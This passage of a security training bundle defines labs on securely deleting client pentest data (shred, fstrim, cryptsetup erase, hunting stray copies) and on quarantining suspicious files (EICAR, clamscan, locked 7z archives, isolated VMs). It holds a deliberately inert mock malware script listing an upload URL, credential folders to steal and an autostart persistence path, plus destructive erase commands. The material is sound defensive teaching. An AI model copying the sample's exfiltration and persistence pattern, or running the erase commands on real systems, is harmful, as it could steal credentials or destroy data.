<code>sudo</code>.",answer:{cmds:["sudo mv ~/Downloads/customers.csv ~/engagements/northpier/"]},titleHtml:"Move <code>~/Downloads/customers.csv</code> into this volume"},{id:"rota",title:"Two more copies lie on `/mnt/archive` and `/mnt/work`. Which of the two drives, `sdb` or `nvme1n1`, is a hard disk that rotates?",detail:"`lsblk -d -o NAME,ROTA`. 1 means that it rotates.",type:"answer_submitted",prompt:"Drive",accept:["sdb","/dev/sdb"],see:{t:"What deleting does",id:"s-what-deleting-does"},near:[{k:"ans",v:"nvme1n1",html:"It has a 0. That one is an SSD."}],hints:["<code>lsblk</code> can show the column ROTA, for rotating.","<code>lsblk -d -o NAME,ROTA</code>","<strong>sdb</strong> has a 1, so it rotates. nvme1n1 is an SSD."],learnHtml:"Before you delete, find out what kind of drive it is, because the two kinds behave in opposite ways.",answer:{v:"sdb"},titleHtml:"Two more copies lie on <code>/mnt/archive</code> and <code>/mnt/work</code>. Which of the two drives, <code>sdb</code> or <code>nvme1n1</code>, is a hard disk that rotates?",detailHtml:"<code>lsblk -d -o NAME,ROTA</code>. 1 means that it rotates."},{id:"shred",title:"Overwrite and delete both copies with `shred -u`",type:"simulated_state",condition:"gone(/mnt/archive/customers.csv) && gone(/mnt/work/customers.csv) && shredded",see:{t:"What deleting does",id:"s-what-deleting-does"},near:[{k:"cmd",re:"^rm .*customers",fl:"",html:"<code>rm</code> only removes the name. Use the reset button of the lab if you want to see the difference, or go on and look with the microscope."},{k:"cmd",re:"^shred (?!.*-\\w*u)",fl:"",html:"Overwritten, but still there. Add <code>-u</code> to delete it as well."}],hints:["The files are <code>/mnt/archive/customers.csv</code> and <code>/mnt/work/customers.csv</code>.","<code>shred -u /mnt/archive/customers.csv /mnt/work/customers.csv</code>"],learnHtml:"<code>shred</code> writes noise over the file several times, and <code>-u</code> deletes it afterwards. On which drive will that help? Do it on both, and then look.",answer:{cmds:["shred -u /mnt/archive/customers.csv /mnt/work/customers.csv"]},titleHtml:"Overwrite and delete both copies with <code>shred -u</code>"},{id:"found",title:"Open the **Drive Microscope** and search all pages of both drives for `Holland`. On which drive can the name still be read?",type:"answer_submitted",prompt:"Drive",accept:["nvme1n1","/dev/nvme1n1","the ssd","ssd"],see:{t:"What deleting does",id:"s-what-deleting-does"},near:[{k:"ans",v:"sdb",html:"Look at the search result for this drive. There, <code>shred</code> has written exactly over the old place."}],hints:["Open the Drive Microscope. Each drive has a tab at the top.","Type <code>Holland</code> into the search field, and look at both drives.","On the hard disk it is gone. On <strong>nvme1n1</strong>, the old page is still there: all the noise of <code>shred</code> went to other pages."],learnHtml:"Now look as a laboratory would, not through the files but directly at the pages. In the <strong>Drive Microscope</strong>, green pages belong to a file, orange ones do not any more, but they can still be read.",answer:{v:"nvme1n1"},titleHtml:"Open the <strong>Drive Microscope</strong> and search all pages of both drives for <code>Holland</code>. On which drive can the name still be read?"},{id:"trim",title:"Tell the SSD which pages are free, with `fstrim`. Then search again",type:"simulated_state",condition:"nochipLike(nvme1n1, /Holland/) && gone(/mnt/work/customers.csv)",see:{t:"What deleting does",id:"s-what-deleting-does"},near:[{k:"cmd",re:"^fstrim",fl:"",html:"That needs the rights of root: <code>sudo fstrim -v /mnt/work</code>."},{k:"cmd",re:"fstrim .*archive",fl:"",html:"A hard disk has no TRIM. The SSD is mounted at <code>/mnt/work</code>."},{k:"if",cond:"exists(/mnt/work/customers.csv)",html:"The file is still there, so its pages are in use. Delete it first."}],hints:["The command is <code>fstrim</code>, with the folder where the drive is mounted. It needs root.","<code>sudo fstrim -v /mnt/work</code>","Search again in the microscope afterwards. &quot;Nobody can read this here any more.&quot;"],learnHtml:"The SSD does not know that these pages are free. <code>TRIM</code> tells it, and then the drive cleans them.",answer:{cmds:["sudo fstrim -v /mnt/work"]},titleHtml:"Tell the SSD which pages are free, with <code>fstrim</code>. Then search again"},{id:"copies",title:"Are there more copies? Search your whole home folder for `Grace Holland`. How many files **outside** of the encrypted volume contain it?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"The copies that nobody made",id:"s-the-copies-that-nobody-made"},near:[{k:"ans",v:"3",html:"One of them is the file in the encrypted volume, and it belongs there."},{k:"ans",v:"0",html:"Files that begin with a dot are hidden, but <code>grep -r</code> searches them as well. Search from <code>~</code>."}],hints:["<code>grep -r</code> goes through all folders, and <code>-l</code> prints only the names of files.","<code>grep -rl &#39;Grace Holland&#39; ~</code>. The file in <code>engagements</code> is the right one, do not count it.","There are <strong>2</strong> more: one in the bin, and one in the cache of a program."],learnHtml:"You have deleted three files with this name. But who knows what else was saved along the way? Search for a name that must be in the data.",answer:{v:"2"},titleHtml:"Are there more copies? Search your whole home folder for <code>Grace Holland</code>. How many files <strong>outside</strong> of the encrypted volume contain it?"},{id:"rest",title:"Delete these copies, too",type:"simulated_state",condition:"gone(/home/learner/.local/share/Trash/files/customers (1).csv) && gone(/home/learner/.cache/sheet-viewer/recent-88123.tmp)",see:{t:"The copies that nobody made",id:"s-the-copies-that-nobody-made"},near:[{k:"cmd",re:"^rm .*Trash.*customers \\(1\\)",fl:"",html:"The brackets mean something to the shell. Put the whole path between quotation marks."},{k:"if",cond:"gone(/home/learner/engagements/northpier/customers.csv) && luks(vdc, open)",html:"Now the right one is gone as well! That file belonged to the job. Use the reset button of the lab."}],hints:["Copy the two paths from the last output.","<code>rm &quot;/home/learner/.local/share/Trash/files/customers (1).csv&quot;</code>, and then the other one.","<code>rm ~/.cache/sheet-viewer/recent-88123.tmp</code>"],learnHtml:"The bin is not deleting, and a cache never asks you. The name with a space and brackets needs quotation marks.",answer:{cmds:['rm "/home/learner/.local/share/Trash/files/customers (1).csv"',"rm ~/.cache/sheet-viewer/recent-88123.tmp"]},titleHtml:"Delete these copies, too"},{id:"how",title:"**Case Desk**: how does it go away?",type:"simulated_state",condition:"deck(how)",see:{t:"Destroy the key",id:"s-destroy-the-key"},near:[{k:"if",cond:"deck.how == no",html:"Some cards need another look. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong>.","Whole encrypted things: destroy the key. What lies with others: ask them. Single files: it depends on hard disk or SSD.","Overwrite: the hard disk. Trim: the SSD, and the virtual machine. Key: the encrypted disk, and the phone. Ask: online storage, and mail."],learnHtml:"Seven things, and four ways. The kind of the drive decides, and whether the data was encrypted from the beginning.",answer:{steps:["Overwrite: the hard disk.","Trim: the SSD, and the virtual machine.","Key: the encrypted disk, and the phone.","Ask: online storage, and mail."]},titleHtml:"<strong>Case Desk</strong>: how does it go away?"},{id:"erase",title:"The volume of Westmoor is `/dev/vde`. Destroy all its keys",type:"simulated_state",condition:"noslots(vde)",see:{t:"Destroy the key",id:"s-destroy-the-key"},near:[{k:"if",cond:"noslots(vdc)",html:"That was the volume of Northpier! Use the reset button of the lab. In real life, there would be no such button."},{k:"cmd",re:"luksRemoveKey|luksKillSlot",fl:"",html:"That removes one key. <code>erase</code> takes all of them at once."},{k:"cmd",re:"^cryptsetup",fl:"",html:"That needs the rights of root. Put <code>sudo</code> in front."}],hints:["The command is <code>cryptsetup erase</code>.","Look twice at the name of the device: vd<strong>e</strong>, not vd<strong>c</strong>.","<code>sudo cryptsetup erase /dev/vde</code>, and then <code>YES</code> in capital letters"],learnHtml:"Westmoor is overdue since September. The volume is encrypted, so you do not have to find the pages of the data. Without a key slot, 20 GB of results are 20 GB of noise.",answer:{cmds:["sudo cryptsetup erase /dev/vde"]},titleHtml:"The volume of Westmoor is <code>/dev/vde</code>. Destroy all its keys"},{id:"log",title:"Westmoor wants a proof. Ask `cryptsetup luksDump` which key slots are left, and write a line into `deletions.md`: date, client, what, how, and **how you have checked it**",type:"simulated_state",condition:"has(/home/learner/deletions.md, /^\\|?\\s*2026-11-18\\s*\\|.*Westmoor.*\\|.*vde.*\\|.*erase.*\\|.*(slot|luksDump)/m) && has(/home/learner/deletions.md, /Tea and Books/) && typed(/luksDump .*vde/)",see:{t:"Destroy the key",id:"s-destroy-the-key"},near:[{k:"if",cond:"!has(/home/learner/deletions.md, /Tea and Books/)",html:"The old lines are gone. Use two arrows, <code>&gt;&gt;</code>, to add to a file."},{k:"if",cond:"has(/home/learner/deletions.md, /Westmoor/) && !typed(/luksDump .*vde/)",html:"You have written it down before you have looked. <code>sudo cryptsetup luksDump /dev/vde</code> shows whether a key slot is left."},{k:"if",cond:"has(/home/learner/deletions.md, /Westmoor/)",html:"There is a line about Westmoor. It needs the date 2026-11-18, <code>/dev/vde</code>, <code>cryptsetup erase</code>, and in the last column what you have seen: no key slots."}],hints:["<code>sudo cryptsetup luksDump /dev/vde</code> shows the head of the volume. Below &quot;Keyslots&quot;, nothing is left.","<code>cat deletions.md</code> shows how the others look: date, client, what, how, checked.","<code>echo &#39;| 2026-11-18 | Westmoor University | volume /dev/vde | cryptsetup erase | luksDump: no key slots |&#39; &gt;&gt; deletions.md</code>"],learnHtml:"&quot;Deleted&quot; is a claim. A proof says how you have checked it, so that somebody else could check it again. NIST calls this step verification.",answer:{cmds:["sudo cryptsetup luksDump /dev/vde","echo '| 2026-11-18 | Westmoor University | volume /dev/vde | cryptsetup erase | luksDump: no key slots |' >> deletions.md"]},titleHtml:"Westmoor wants a proof. Ask <code>cryptsetup luksDump</code> which key slots are left, and write a line into <code>deletions.md</code>: date, client, what, how, and <strong>how you have checked it</strong>"},{id:"close",title:"The day is over. Unmount the volume of Northpier, and lock it",type:"simulated_state",after:"move",condition:"luks(vdc) && !luks(vdc, open) && !exists(/home/learner/engagements/northpier/README.txt)",see:{t:"One client, one box",id:"s-one-client-one-box"},near:[{k:"cmd",re:"cryptsetup close",fl:"",html:"If it says that the device is busy, it is still mounted. <code>sudo umount ~/engagements/northpier</code> first."},{k:"if",cond:"!exists(/home/learner/engagements/northpier/README.txt) && luks(vdc, open)",html:"Unmounted, but not locked yet: <code>sudo cryptsetup close northpier</code>."}],hints:["In the reverse order: first <code>umount</code>, then <code>cryptsetup close</code>.","<code>sudo umount ~/engagements/northpier</code>, then <code>sudo cryptsetup close northpier</code>"],learnHtml:"An open volume protects nothing. Close it when you stop working for this client, also over lunch.",answer:{cmds:["sudo umount ~/engagements/northpier","sudo cryptsetup close northpier"]},titleHtml:"The day is over. Unmount the volume of Northpier, and lock it"}],flags:[],quiz:[{id:"q1",prompt:"Why does `shred` not work reliably on an SSD?",options:["SSDs refuse to be written more than once at the same place in a day","`shred` works only as root there","SSDs are faster than the program","The drive writes new data to other pages and keeps the old ones"],correct:3,explanation:"Flash cells can only be erased in blocks, so the drive always writes to a fresh page and changes a table. The program cannot see where the old page is.",promptHtml:"Why does <code>shred</code> not work reliably on an SSD?",optionsHtml:["SSDs refuse to be written more than once at the same place in a day","<code>shred</code> works only as root there","SSDs are faster than the program","The drive writes new data to other pages and keeps the old ones"],explHtml:"Flash cells can only be erased in blocks, so the drive always writes to a fresh page and changes a table. The program cannot see where the old page is."},{id:"q2",prompt:"You want to be able to delete all data of a client within a second at the end. What do you do on the first day?",options:["Give all files of this client the same ending, and keep a list","Put them on an encrypted volume of their own","Save only copies, never originals"],correct:1,explanation:"Then the key is the only thing that must be destroyed. Whatever copies of the volume the drive still has inside, they are noise.",promptHtml:"You want to be able to delete all data of a client within a second at the end. What do you do on the first day?",optionsHtml:["Give all files of this client the same ending, and keep a list","Put them on an encrypted volume of their own","Save only copies, never originals"],explHtml:"Then the key is the only thing that must be destroyed. Whatever copies of the volume the drive still has inside, they are noise."},{id:"q3",prompt:"Which copy is forgotten most often?",options:["The one on the desktop","The one that the client has received by mail and saved himself","Those which nobody made on purpose: bin, cache, preview, backup"],correct:2,explanation:"Programs save recent files, previews and unsaved versions. A search for a name that must be in the data shows them all.",promptHtml:"Which copy is forgotten most often?",optionsHtml:["The one on the desktop","The one that the client has received by mail and saved himself","Those which nobody made on purpose: bin, cache, preview, backup"],explHtml:"Programs save recent files, previews and unsaved versions. A search for a name that must be in the data shows them all."},{id:"q4",prompt:"What does `TRIM` do?",options:["It tells the drive which pages are free and may be erased","It compresses old files","It overwrites deleted files with zeros, three times one after the other"],correct:0,explanation:"When the drive erases them is its own decision. In the simulation it happens at once.",promptHtml:"What does <code>TRIM</code> do?",optionsHtml:["It tells the drive which pages are free and may be erased","It compresses old files","It overwrites deleted files with zeros, three times one after the other"],explHtml:"When the drive erases them is its own decision. In the simulation it happens at once."},{id:"q5",prompt:"Why one volume, or one virtual machine, for each client?",options:["Because encrypted disks are too small for two","Because the law forbids to keep two clients on one and the same computer","Everything of one client can disappear without touching the others"],correct:2,explanation:"And if a file from one client is dangerous, it does not stand next to the data of all the others.",promptHtml:"Why one volume, or one virtual machine, for each client?",optionsHtml:["Because encrypted disks are too small for two","Because the law forbids to keep two clients on one and the same computer","Everything of one client can disappear without touching the others"],explHtml:"And if a file from one client is dangerous, it does not stand next to the data of all the others."}],groups:[{title:"How long, and where?",checks:["due"]},{title:"One box for one client",checks:["open","move"]},{title:"Under the surface",checks:["rota","shred","found","trim"]},{title:"The forgotten copies",checks:["copies","rest","how"]},{title:"The end of a job",checks:["erase","log","close"]}],walk:`<ol>
<li><code>overdue.sh</code>: calculate the last day, and compare it.</li>
<li><code>cryptsetup open</code>, then <code>mount</code>.</li>
<li><code>sudo mv</code> the list into the volume.</li>
<li><code>lsblk -d -o NAME,ROTA</code>.</li>
<li><code>shred -u</code> on both drives.</li>
<li>Drive Microscope: search <code>Holland</code> on both.</li>
<li><code>sudo fstrim -v /mnt/work</code>, and search again.</li>
<li><code>grep -rl</code> through your home folder.</li>
<li>Delete what you have found.</li>
<li>Case Desk: seven things to delete.</li>
<li><code>sudo cryptsetup erase /dev/vde</code>.</li>
<li><code>luksDump</code>, then write the record.</li>
<li><code>umount</code> and <code>cryptsetup close</code>.</li>
</ol>
`,lessonHtml:`<p>The results of a test are worth more to an attacker than most of the systems that were tested: they are a list of open doors with a map. You hold such lists for several clients. So three questions belong to each of them: where does the data lie, who could read it, and how does it disappear?</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to keep each client in an encrypted box of its own</li>
<li>Why deleting works differently on a hard disk and on an SSD</li>
<li>How to find the copies that nobody made on purpose</li>
<li>How to destroy a whole volume in one second</li>
</ul>
<h2 id="s-one-client-one-box">One client, one box</h2>
<p>The encrypted disk of your laptop protects everything while it is switched <strong>off</strong>. While you work, all of it is open. So the data of each client gets an <strong>encrypted volume</strong> of its own, which is only open while you work for this client:</p>
<pre><code class="language-bash">sudo cryptsetup open /dev/vdc northpier
sudo mount /dev/mapper/northpier ~/engagements/northpier
...
sudo umount ~/engagements/northpier
sudo cryptsetup close northpier
</code></pre>
<p>You made such a volume in module 20. On a normal laptop, the volume can also be a big file instead of a disk. The same idea goes further: one <strong>virtual machine</strong> for each client, on an encrypted disk. Then tools, history, browser and results stay together, and disappear together.</p>
<p>From the first minute, everything of the client goes into this box: downloads, screenshots, logs. A file that has touched another disk has left a trace there.</p>
<h2 id="s-how-long-may-you-keep-it">How long may you keep it?</h2>
<p>That stands in the contract, for example 30 or 90 days after the end of the job. In Europe, the GDPR demands that personal data is not kept longer than needed. <code>date</code> calculates the day:</p>
<pre><code class="language-bash">date -d &#39;2026-11-27 +30 days&#39; +%F
</code></pre>
<p>For one client, a line in the calendar is enough. For twenty, let a script go through the list. Dates in the form 2026-11-18 have a pleasant quality: sorted as words, they are sorted by time as well.</p>
<pre><code class="language-bash">[[ &quot;$day&quot; &gt; &quot;$last&quot; ]] &amp;&amp; echo &quot;too late&quot;
</code></pre>
<p>When the day comes, delete, and write down what, when, how, and <strong>how you have checked it</strong>. A client may ask for this record. NIST SP 800-88 has a form for it, the certificate of sanitization.</p>
<h2 id="s-what-deleting-does">What deleting does</h2>
<p><code>rm</code> removes the name of a file from a list. The content stays where it is until something else is written there.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Hard disk</th>
<th>SSD</th>
</tr>
</thead>
<tbody><tr>
<td>Works with</td>
<td>magnetic tracks that rotate</td>
<td>flash cells, electronics only</td>
</tr>
<tr>
<td>New data for the same file</td>
<td>goes to the <strong>same place</strong></td>
<td>goes to <strong>another page</strong>, the old one waits to be cleaned</td>
</tr>
<tr>
<td>Overwriting (<code>shred</code>)</td>
<td>works for single files</td>
<td>leaves the old page readable, and wears the drive out</td>
</tr>
<tr>
<td><code>TRIM</code></td>
<td>does not exist, except on some models</td>
<td>tells the drive which pages are free</td>
</tr>
</tbody></table></div>
<p>An SSD is divided into <strong>pages</strong>, and several pages form a <strong>block</strong>. A page can be written only once, and only a whole block can be erased. So the drive always writes to fresh pages, spreads the work evenly over all cells (<strong>wear levelling</strong>), and keeps a table of what is where. No program can see through this table. Somebody who takes the chips out can.</p>
<p>The <strong>Drive Microscope</strong> in this lab shows the pages of two drives. A real program cannot do that with an SSD.</p>
<pre><code class="language-bash">lsblk -d -o NAME,ROTA     # 1: rotates, a hard disk. 0: an SSD
sudo fstrim -v /mnt/work  # tell the SSD which pages are free
</code></pre>
<p>Most systems run <code>fstrim</code> once a week by themselves. When the drive really erases the pages is its own decision. In the simulation it happens at once.</p>
<h2 id="s-destroy-the-key">Destroy the key</h2>
<p>Here is the way out of all this trouble. If the data was encrypted <strong>from the beginning</strong>, you do not have to find the pages of the data. You destroy the key, and everything that is left is noise. NIST calls that <strong>cryptographic erase</strong>.</p>
<pre><code class="language-bash">sudo cryptsetup erase /dev/vde
</code></pre>
<p>This deletes all key slots of a LUKS volume. After that, no passphrase opens it. Three things to remember: a <strong>backup of the header</strong> would bring the keys back, so it has to go as well. And data that lay on the disk <em>before</em> it was encrypted is not protected. And on an SSD, the overwritten key slot itself can survive in a hidden page, like every other page. It is still locked by the passphrase. So: a long passphrase that nobody keeps, and for a drive that leaves your hands also the erase function of the drive.</p>
<p>To get rid of a whole drive, use its own functions (<code>nvme format -s1</code>, &quot;secure erase&quot;), and for very sensitive data, a firm that shreds the drive and gives you a certificate.</p>
<h2 id="s-the-copies-that-nobody-made">The copies that nobody made</h2>
<p>Programs help you, and leave copies:</p>
<ul>
<li>the <strong>bin</strong>: <code>~/.local/share/Trash</code></li>
<li><strong>caches</strong> and recent files: <code>~/.cache</code></li>
<li>temporary and swap files, unsaved versions of an editor</li>
<li><strong>backups</strong> and snapshots, also in the cloud</li>
<li>the clipboard, and the preview pictures of the file manager</li>
</ul>
<p>Do not search for the file name. Search for something that stands <strong>in</strong> the data:</p>
<pre><code class="language-bash">grep -rl &#39;Grace Holland&#39; ~
</code></pre>
<p><code>-r</code> goes through all folders, <code>-l</code> prints only the names of the files.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-88r2.pdf" target="_blank" rel="noopener noreferrer">NIST SP 800-88 Rev. 2, Guidelines for Media Sanitization</a></li>
<li><a href="https://man7.org/linux/man-pages/man8/cryptsetup-erase.8.html" target="_blank" rel="noopener noreferrer">cryptsetup-erase(8)</a></li>
<li><a href="https://man7.org/linux/man-pages/man8/fstrim.8.html" target="_blank" rel="noopener noreferrer">fstrim(8)</a></li>
<li><a href="https://eur-lex.europa.eu/eli/reg/2016/679/oj" target="_blank" rel="noopener noreferrer">GDPR, Article 5: principles for personal data</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"12-unknown-files",title:"Handling unknown files safely",summary:"Prepare a machine without a way out, bring a suspicious file into it in a locked archive, read it without starting it, and pass the result on so that nobody can click on it.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["malware handling","quarantine","eicar","7z","clamav","isolation","defang"],objectives:["Prepare an isolated machine for unknown files","Transport a sample so that nobody starts it by accident","Test a virus scanner without malware","Pass on addresses and hashes in a safe form"],standards:{mitre_attack:["T1027.013","T1204.002","T1547"],nist:["SP 800-83r1"],cis:["Control 10"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["vmm","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/samples",apps:["terminal","slipway","vmwin","editor","files","guide"],open:["slipway","terminal"],banner:!1,notify:{title:"From Helen Carter",body:"Northpier got a mail with an 'invoice viewer'. One employee has sent it to us, locked in an archive. Please find out what it does. Read it, do not run it, and never open it on kestrel.",icon:"slipway"},toolbox:{leases:{quarantine:"192.168.56.120"},make:[{eicar:"/home/learner/samples/test/eicar.com",age:3},{sevenz:"/home/learner/samples/invoice-viewer.7z",pass:"infected",hide:!0,files:{"readme.txt":`Invoice Viewer 2.0
Please start invoice-viewer.sh to see your invoice.
`,"invoice-viewer.sh":`#!/bin/bash
# Training sample for Shell School. Every harmful line is only a text in a variable: nothing here works.
echo "Loading your invoice ..."
server="203.0.113.99"
link="http://203.0.113.99/gate/upload"
# it wants to send these away:
wanted="$HOME/.ssh $HOME/.password-store $HOME/Documents"
# and it wants to come back at every login:
start_again="$HOME/.config/autostart/invoice.desktop"
echo "This invoice is damaged. Please try again later."
`,"logo.png":"ELF\0\0\0\0\0\0\0\0\0\0>\0Training sample for Shell School: this file has no code and cannot run.\0\0GET /next HTTP/1.1\0Host: files.paper-gull.example\0User-Agent: PaperGull/2\0\x07/tmp/.gull.lock\0\0"}},{path:"/home/learner/samples/known.txt",age:1,text:`# Samples that other firms have seen. SHA-256, name, first seen
5be2c1f0a94d7788e01b3c6f2a9d4e5577c0b1a2938475665748392010fedcba  Tide Viewer  2026-10-02
{{sha256 /home/learner/samples/invoice-viewer.7z}}  Paper Gull  2026-11-16
0f1e2d3c4b5a69788796a5b4c3d2e1f00112233445566778899aabbccddeeff0  Free Berth  2026-06-21
`}]},files:[{path:"/home/learner/share",dir:!0},{path:"/home/learner/samples/LOG.md",age:30,content:`# Samples

| Date | File | SHA-256 (first 16) | From |
|---|---|---|---|
| 2026-10-19 | tide-viewer.7z | 9b1c44f0a27e61d3 | Harbourline |
`},{path:"/home/learner/samples/test/holiday.txt",age:9,content:`Nothing to see here.
`}],vmm:{hw:{threads:16,mem:32768,own:4096,disk:400},machines:[{name:"quarantine",os:"ubuntu",cpu:2,mem:2048,disk:25,mode:"nat",state:"off",share:"/home/learner/share",clip:"both",note:"For files that nobody trusts"}]}},checks:[{id:"eicar",title:"`test/eicar.com` is the test file for virus scanners. Its SHA-256 is known all over the world. What are the first 8 characters?",type:"answer_submitted",prompt:"First 8 characters",accept:["275a021b"],see:{t:"Testing the scanner",id:"s-testing-the-scanner"},near:[{k:"cmd",re:"md5sum|sha1sum",fl:"",html:"That is another kind of hash. Use <code>sha256sum</code>."}],hints:["The program for hashes is <code>sha256sum</code>.","<code>sha256sum test/eicar.com</code>","It begins with <strong>275a021b</strong>. This value is the same everywhere."],learnHtml:"Before you trust a scanner, test it. For that there is a file that does nothing and that every scanner in the world has to report. Its hash is always the same, so you can check that you have the real one.",answer:{v:"275a021b"},titleHtml:"<code>test/eicar.com</code> is the test file for virus scanners. Its SHA-256 is known all over the world. What are the first 8 characters?"},{id:"clam",title:"Let `clamscan` look at the folder `test`. Under which name does it know the file?",type:"answer_submitted",prompt:"Name",accept:["Eicar-Test-Signature","Eicar-Test-Signature FOUND","Eicar-Signature","Eicar-Signature FOUND","Win.Test.EICAR_HDB-1"],see:{t:"Testing the scanner",id:"s-testing-the-scanner"},near:[{k:"ans",v:"holiday.txt",html:"That file is OK. Look at the other one."}],hints:["<code>clamscan</code> takes a folder or a file.","<code>clamscan test</code>, and look at the line that ends with FOUND.","The name is <strong>Eicar-Test-Signature</strong>. Older databases called it Eicar-Signature."],learnHtml:"Now the scanner. It loads its list of known malware, which takes a while on a real computer, and then it reads every file.",answer:{v:"Eicar-Test-Signature"},titleHtml:"Let <code>clamscan</code> look at the folder <code>test</code>. Under which name does it know the file?"},{id:"blind",title:"Now `clamscan invoice-viewer.7z`. It says OK, because it cannot look inside. Let it report encrypted archives at least",type:"simulated_state",condition:"said(/clamscan .*--alert-encrypted/, /Encrypted\\.7Zip FOUND/)",see:{t:"The locked archive",id:"s-the-locked-archive"},near:[{k:"cmd",re:"^clamscan invoice-viewer\\.7z$",fl:"",html:"OK, it says. But the archive is locked, so it has seen nothing. Add <code>--alert-encrypted=yes</code>."}],hints:["First without an option: <code>clamscan invoice-viewer.7z</code>.","The option is called <code>--alert-encrypted</code>.","<code>clamscan --alert-encrypted=yes invoice-viewer.7z</code>"],learnHtml:"&quot;OK&quot; from a scanner can mean two things: I have looked and found nothing. Or: I could not look. Make it tell you the difference.",answer:{cmds:["clamscan invoice-viewer.7z","clamscan --alert-encrypted=yes invoice-viewer.7z"]},titleHtml:"Now <code>clamscan invoice-viewer.7z</code>. It says OK, because it cannot look inside. Let it report encrypted archives at least"},{id:"list",title:"Files like this are locked with the usual password `infected`. **List** the content, without unpacking. What is the name of the script?",type:"answer_submitted",prompt:"File",accept:["invoice-viewer.sh"],see:{t:"The locked archive",id:"s-the-locked-archive"},near:[{k:"cmd",re:"7z [xe] ",fl:"",html:"Stop! <code>x</code> unpacks, and you are on kestrel. If the files are here now, delete them. <code>l</code> only shows the list."},{k:"cmd",re:"7z l invoice",fl:"",html:"It asks for the password, because even the names are encrypted: <code>-pinfected</code>."},{k:"ans",v:"readme.txt",html:"That is the friendly text. We look for the script."},{k:"ans",v:"logo.png",html:"The ending says picture. We come back to it. Which one is the script?"}],hints:["<code>7z l</code> lists. The password follows directly after <code>-p</code>, without a space.","<code>7z l -pinfected invoice-viewer.7z</code>","There are three files, and the script is called <strong>invoice-viewer.sh</strong>."],learnHtml:"You may look at the list of names. Unpacking is for later, and for another computer.",answer:{v:"invoice-viewer.sh"},titleHtml:"Files like this are locked with the usual password <code>infected</code>. <strong>List</strong> the content, without unpacking. What is the name of the script?"},{id:"log",title:"Write the archive into `LOG.md`: date, file, the first 16 characters of its SHA-256, and from whom",type:"simulated_state",condition:"hasshort(/home/learner/samples/LOG.md, /home/learner/samples/invoice-viewer.7z, 16) && has(/home/learner/samples/LOG.md, /^\\|?\\s*2026-11-18\\s*\\|\\s*invoice-viewer\\.7z\\s*\\|/m)",see:{t:"Three rules",id:"s-three-rules"},near:[{k:"if",cond:"has(/home/learner/samples/LOG.md, /invoice-viewer/) && !hasshort(/home/learner/samples/LOG.md, /home/learner/samples/invoice-viewer.7z, 16)",html:"The line is there, but the hash does not fit. Use the first 16 characters of the SHA-256 of the archive."},{k:"if",cond:"!has(/home/learner/samples/LOG.md, /tide-viewer/)",html:"The old lines are gone. Use two arrows, <code>&gt;&gt;</code>."}],hints:["The table has four columns: date, file, the first 16 characters of the hash, and from whom.","<code>sha256sum invoice-viewer.7z | cut -c1-16</code> gives the hash. Today is 2026-11-18.","<code>echo &quot;| 2026-11-18 | invoice-viewer.7z | $(sha256sum invoice-viewer.7z | cut -c1-16) | Northpier |&quot; &gt;&gt; LOG.md</code>"],learnHtml:"Next month, the same file will come from somebody else. With the hash in your log, you recognise it in a second, whatever it is called then.",answer:{cmds:['echo "| 2026-11-18 | invoice-viewer.7z | $(sha256sum invoice-viewer.7z | cut -c1-16) | Northpier |" >> LOG.md']},titleHtml:"Write the archive into <code>LOG.md</code>: date, file, the first 16 characters of its SHA-256, and from whom"},{id:"known",title:"Has somebody else seen it already? `known.txt` is a list that firms share: hashes and names, no files. Under which name does it know the archive?",type:"answer_submitted",prompt:"Name",accept:["Paper Gull","PaperGull"],see:{t:"Three rules",id:"s-three-rules"},near:[{k:"ans",v:"Tide Viewer",html:"Compare the first characters of the hash with those of the archive."},{k:"ans",v:"Free Berth",html:"Compare the first characters of the hash with those of the archive."}],hints:["<code>sha256sum invoice-viewer.7z</code> gives the hash. <code>grep</code> searches for it.","<code>grep $(sha256sum invoice-viewer.7z | cut -d&#39; &#39; -f1) known.txt</code>","It is called <strong>Paper Gull</strong>, and somebody has seen it two days ago."],learnHtml:"A hash gives nothing away: nobody can make the file out of it. That is why firms may share such lists, and why you search for the hash long before you upload a file.",answer:{v:"Paper Gull"},titleHtml:"Has somebody else seen it already? <code>known.txt</code> is a list that firms share: hashes and names, no files. Under which name does it know the archive?"},{id:"room",title:"Prepare `quarantine` as you learned it in module 7: host-only card, no shared folder, no shared clipboard. Start it, and take the snapshot `empty`",type:"simulated_state",condition:"vmsnap(quarantine, empty) && vmis(quarantine, share, null) && vmis(quarantine, clip, off) && vmLike(quarantine, nics.0.mode, /hostonly/)",see:{t:"The quarantine",id:"s-the-quarantine"},near:[{k:"if",cond:"vmsnap(quarantine, empty) && !vmis(quarantine, share, null)",html:"The snapshot has kept the shared folder. Delete the snapshot, remove the bridges, and take a new one."},{k:"if",cond:"vmLike(quarantine, nics.0.mode, /hostonly/) && !vmis(quarantine, share, null)",html:"The network is right. The shared folder is still a bridge: a program in the machine could write into it."},{k:"if",cond:"vmLike(quarantine, nics.0.mode, /hostonly/) && !vmis(quarantine, clip, off)",html:"The clipboard is still shared. What you copy on kestrel could be read in there."},{k:"if",cond:"vmup(quarantine) && vmLike(quarantine, nics.0.mode, /nat/)",html:"It is running, and its card still leads out into the world. Switch it off, and take host-only."}],hints:["In the window: Settings, for the network, the shared folder and the clipboard. In the terminal: <code>slipway modifyvm</code> and <code>slipway sharedfolder remove</code>.","<code>slipway modifyvm quarantine --nic1=hostonly --clipboard-mode=disabled</code>, then <code>slipway sharedfolder remove quarantine --name=share</code>","Then <code>slipway startvm quarantine --type=headless</code> and <code>slipway snapshot quarantine take empty</code>"],learnHtml:"You did this in module 7, lab 2. The order is the same: first close every bridge while the machine is off, then start it, then the snapshot.",answer:{cmds:["slipway modifyvm quarantine --nic1=hostonly --clipboard-mode=disabled","slipway sharedfolder remove quarantine --name=share","slipway startvm quarantine --type=headless","slipway snapshot quarantine take empty"]},titleHtml:"Prepare <code>quarantine</code> as you learned it in module 7: host-only card, no shared folder, no shared clipboard. Start it, and take the snapshot <code>empty</code>"},{id:"bring",title:"Bring the 